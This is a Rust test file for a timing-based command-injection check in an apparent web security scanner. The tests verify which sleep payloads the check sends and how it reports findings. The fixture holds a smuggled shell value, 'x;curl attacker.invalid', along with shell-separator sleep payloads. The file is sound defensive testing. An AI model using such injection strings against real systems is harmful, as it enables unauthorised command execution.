//! Built-answer tests for the bundled timing-only command-injection check.

use std::sync::mpsc;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use teapot_core::findings::{Confidence, EvidenceRole};
use teapot_core::flow::connection::Scheme;
use teapot_core::flow::{
    Annotations, ConnectionFacts, Destination, Flow, FlowId, FlowState, Headers, HttpVersion,
    Origin, Provenance, Request, RequestLine, Response, StatusLine, Timing, WireBytes,
};
use teapot_core::points::{Options, points};

use super::*;
use crate::api::check_ctx::{
    ActiveCall, CheckOp, CheckResponse, CheckValue, ReportRequest, ResponseClass, TimingRequest,
    TimingResult,
};
use crate::handoff::{BodyState, FlowSnapshot, OpId};
use crate::loader::bundled::ALL;
use crate::loader::{Choice, Planned, ScriptFile, check_setup, commit, prepare};
use crate::ops::{Caller, CompletionFn, Job, JobId, JobKind, JobResult, OpRunner, OpValue};
use crate::script::{Generation, ScriptId, Source};

const HANG: Duration = Duration::from_secs(30);
const CHECK: &str = "cmdi.time";
const ORIGINAL: &str = "x;curl attacker.invalid";
const BENIGN: &str = "127.0.0.1";

struct Fake {
    /// bn-36jp: ordinary sends (the check must make none: its delays go
    /// only through ctx:timing, on the lane).
    sent: Mutex<Vec<String>>,
    result: Mutex<Option<TimingResult>>,
    request: Mutex<Option<TimingRequest>>,
    reports: Mutex<Vec<ReportRequest>>,
}

fn answer(body: &[u8], flow: u64) -> CheckResponse {
    CheckResponse {
        class: ResponseClass::Answered,
        status: Some(200),
        headers: Headers::default(),
        body: body.to_vec(),
        length: body.len() as u64,
        truncated: false,
        elapsed: Duration::from_millis(5),
        blocked: None,
        flow: Some(FlowId(flow)),
        refused: None,
        message: None,
    }
}

fn timing(verdict: &str) -> TimingResult {
    let confirmed = verdict == TimingResult::CONFIRMED;
    TimingResult {
        verdict: verdict.to_owned(),
        reason: (!confirmed).then(|| "order".to_owned()),
        message: verdict.to_owned(),
        confidence: confirmed.then_some(Confidence::Firm),
        detail: serde_json::json!({
            "latency_ms": 5,
            "tolerance_ms": 500,
            "rounds": [{"control_ms": 5, "delay_ms": [2005, 4005]}],
        }),
        evidence: if confirmed {
            vec![
                (answer(b"pong", 50), EvidenceRole::Control),
                (answer(b"pong", 51), EvidenceRole::Evidence),
                (answer(b"pong", 52), EvidenceRole::Evidence),
            ]
        } else {
            Vec::new()
        },
    }
}

impl OpRunner for Fake {
    fn start(&self, _job: JobId, _op: OpId, request: OpRequest, done: CompletionFn) {
        let OpRequest::Check(op) = request else {
            panic!("only check ops are expected");
        };
        let value = match op {
            // bn-3bhm added CheckOp::Readback; only stored checks issue it.
            CheckOp::Readback(_) => unreachable!("only a stored check uses ctx:readback"),
            CheckOp::Oob => unreachable!("only a blind check uses ctx:oob"),
            CheckOp::Timing(request) => {
                *self.request.lock().expect("lock") = Some(*request);
                CheckValue::Timing(Box::new(
                    self.result.lock().expect("lock").take().expect("result"),
                ))
            }
            CheckOp::Report(report) => {
                self.reports.lock().expect("lock").push(*report);
                CheckValue::Reported {
                    finding: 1,
                    new: true,
                }
            }
            // bn-36jp: recorded, so a test can show there is none.
            CheckOp::Send(edit) => {
                self.sent
                    .lock()
                    .expect("lock")
                    .push(String::from_utf8_lossy(&edit.payload).into_owned());
                CheckValue::Response(Box::new(answer(b"pong", 40)))
            }
            CheckOp::Baseline => unreachable!("the command check needs no baseline"),
        };
        done(Ok(OpValue::Check(value)));
    }

    fn cancel(&self, _job: JobId) {}
}

fn pack() -> crate::check::Setup {
    Box::new(|lua: &Lua| {
        check_setup(crate::loader::bundled::LIBRARY)(lua)?;
        let files: Vec<ScriptFile> = ALL
            .iter()
            .map(|bundled| {
                ScriptFile::new(
                    ScriptId::new(bundled.name, Source::Bundled, None),
                    bundled.text.as_bytes().to_vec(),
                )
            })
            .collect();
        let prepared = prepare(lua, Generation(1), &files, &|| {});
        for (result, file) in prepared.iter().zip(&files) {
            assert!(result.is_ok(), "{}: {result:?}", file.id.name);
        }
        let plan: Vec<Planned> = files
            .iter()
            .map(|file| Planned {
                name: file.id.name.clone(),
                choice: Choice::New,
            })
            .collect();
        commit(lua, Generation(1), &plan).map_err(|e| mlua::Error::runtime(format!("{e:?}")))?;
        Ok(())
    })
}

fn snapshot() -> FlowSnapshot {
    let timing: Timing = serde_json::from_str(
        r#"{"start":"2026-11-19T10:00:00Z","headers_done":null,"body_done":null}"#,
    )
    .expect("timing");
    FlowSnapshot {
        flow: Flow {
            http_version: None,
            h2_stream: None,
            id: FlowId(7),
            state: FlowState::Complete,
            origin: Origin::Proxy,
            parent: None,
            provenance: Provenance::Relayed,
            destination: Some(Destination {
                scheme: Scheme::Http,
                host: "shop.example.com".to_owned(),
                port: 80,
            }),
            connection: ConnectionFacts::default(),
            request: Request {
                line: Some(RequestLine {
                    method: "GET".into(),
                    target: "/ping?host=x%3Bcurl%20attacker.invalid".into(),
                    version: HttpVersion::Http11,
                }),
                headers: Headers::default(),
                body: None,
                trailers: None,
                raw_head: WireBytes::default(),
                anomalies: vec![],
                timing: timing.clone(),
            },
            request_sent: None,
            response: Some(Response {
                line: Some(StatusLine {
                    version: HttpVersion::Http11,
                    status: 200,
                    reason: "".into(),
                }),
                headers: Headers::default(),
                body: None,
                trailers: None,
                raw_head: WireBytes::default(),
                anomalies: vec![],
                timing,
            }),
            response_sent: None,
            tunnel: None,
            websocket: None,
            error: None,
            annotations: Annotations::default(),
        },
        request_body: BodyState::None,
        response_body: BodyState::Buffered {
            decoded: b"pong".to_vec(),
            raw: None,
        },
        in_scope: true,
    }
}

struct Outcome {
    request: TimingRequest,
    reports: Vec<ReportRequest>,
}

/// A run whose ctx:timing gives `result`.
fn run_with(result: TimingResult) -> Outcome {
    let (request, reports, sent) = run_timed(result);
    assert!(sent.is_empty(), "an ordinary send: {sent:?}");
    Outcome {
        request: request.expect("timing"),
        reports,
    }
}

/// A run whose ctx:timing gives `result`: the timing request, the reports
/// and the ordinary sends.
fn run_timed(result: TimingResult) -> (Option<TimingRequest>, Vec<ReportRequest>, Vec<String>) {
    let fake = Arc::new(Fake {
        sent: Mutex::new(Vec::new()),
        result: Mutex::new(Some(result)),
        request: Mutex::new(None),
        reports: Mutex::new(Vec::new()),
    });
    let runner: Arc<dyn OpRunner> = Arc::clone(&fake) as Arc<dyn OpRunner>;
    let host = CheckHost::start(Limits::default(), runner, pack()).expect("start");
    let snap = snapshot();
    let point = points(&snap.flow.request, b"", &Options::default())
        .into_iter()
        .find(|point| point.name == "host")
        .expect("host point");
    let (tx, rx) = mpsc::channel::<(JobId, JobResult)>();
    host.submit(Job {
        id: JobId(1),
        kind: JobKind::Active(Box::new(ActiveCall {
            macro_target: false,
            nonce: String::new(),
            script: "active-oscmd".to_owned(),
            check: CHECK.to_owned(),
            flow: Arc::new(snap),
            point: Some(point),
            probe: None,
        })),
        caller: Caller {
            script: Some("active-oscmd".to_owned()),
            depth: 0,
        },
        done: Box::new(move |result| {
            let _ = tx.send((JobId(1), result));
        }),
    })
    .expect("queued");
    let (_, result) = rx.recv_timeout(HANG).expect("done");
    result.unwrap_or_else(|e| panic!("the run failed: {e:?}"));
    host.stop();
    let request = fake.request.lock().expect("lock").clone();
    let reports = fake.reports.lock().expect("lock").clone();
    let sent = fake.sent.lock().expect("lock").clone();
    (request, reports, sent)
}

fn text(bytes: &[u8]) -> &str {
    std::str::from_utf8(bytes).expect("UTF-8")
}

#[test]
fn a_confirmed_measurement_reports_firm_with_timing_evidence() {
    let outcome = run_with(timing("confirmed"));
    assert_eq!(outcome.reports.len(), 1);
    let report = &outcome.reports[0];
    assert_eq!(report.confidence, Confidence::Firm);
    assert_eq!(report.detail["technique"], "time");
    assert_eq!(report.detail["kind"], "sleep-only-shell-separators");
    assert_eq!(report.evidence.len(), 3);
    assert_eq!(outcome.request.delays[0].1, Duration::from_secs(2));
    assert_eq!(outcome.request.delays[1].1, Duration::from_secs(4));
}

#[test]
fn not_confirmed_and_refused_measurements_are_silent() {
    assert_eq!(run_with(timing("not-confirmed")).reports.len(), 0);
    assert_eq!(
        run_with(TimingResult::refused("payload-ceiling", "refused"))
            .reports
            .len(),
        0
    );
}

#[test]
fn every_separator_payload_contains_sleeps_and_nothing_else() {
    let outcome = run_with(timing("not-confirmed"));
    assert_eq!(text(&outcome.request.control.payload), BENIGN);
    for ((edit, _), seconds) in outcome.request.delays.iter().zip([2, 4]) {
        let payload = text(&edit.payload);
        assert_eq!(
            payload,
            format!("{BENIGN};sleep {seconds}|sleep 0&&sleep 0`sleep 0`$(sleep 0)"),
            "the full payload set has a closed positive grammar"
        );
        assert!(
            !payload.contains(ORIGINAL),
            "captured input leaked: {payload}"
        );
    }
}

#[test]
fn the_finding_records_categories_and_numbers_not_payloads() {
    let outcome = run_with(timing("confirmed"));
    let detail = format!("{:?}", outcome.reports[0].detail);
    assert!(!detail.contains(ORIGINAL), "{detail}");
    assert!(!detail.contains(";sleep"), "{detail}");
    assert!(!detail.contains("file:///"), "{detail}");
    assert!(outcome.reports[0].detail.get("verify").is_none());
}

/// bn-36jp: the check never sends a delay as an ordinary request: its one
/// ctx:timing asks for the screen (the shorter delay, sent on the lane
/// first), and a screen that was not a suspect reports nothing.
#[test]
fn the_screen_goes_through_the_lane_and_a_not_suspected_screen_reports_nothing() {
    let (request, reports, sent) = run_timed(timing("confirmed"));
    assert!(sent.is_empty(), "{sent:?}");
    let request = request.expect("timing");
    assert!(request.screen);
    assert_eq!(
        text(&request.delays[0].0.payload),
        format!("{BENIGN};sleep 2|sleep 0&&sleep 0`sleep 0`$(sleep 0)")
    );
    assert_eq!(reports.len(), 1);
    let (request, reports, sent) = run_timed(timing(TimingResult::NOT_SUSPECTED));
    assert!(sent.is_empty() && request.is_some(), "{sent:?}");
    assert_eq!(reports.len(), 0);
}
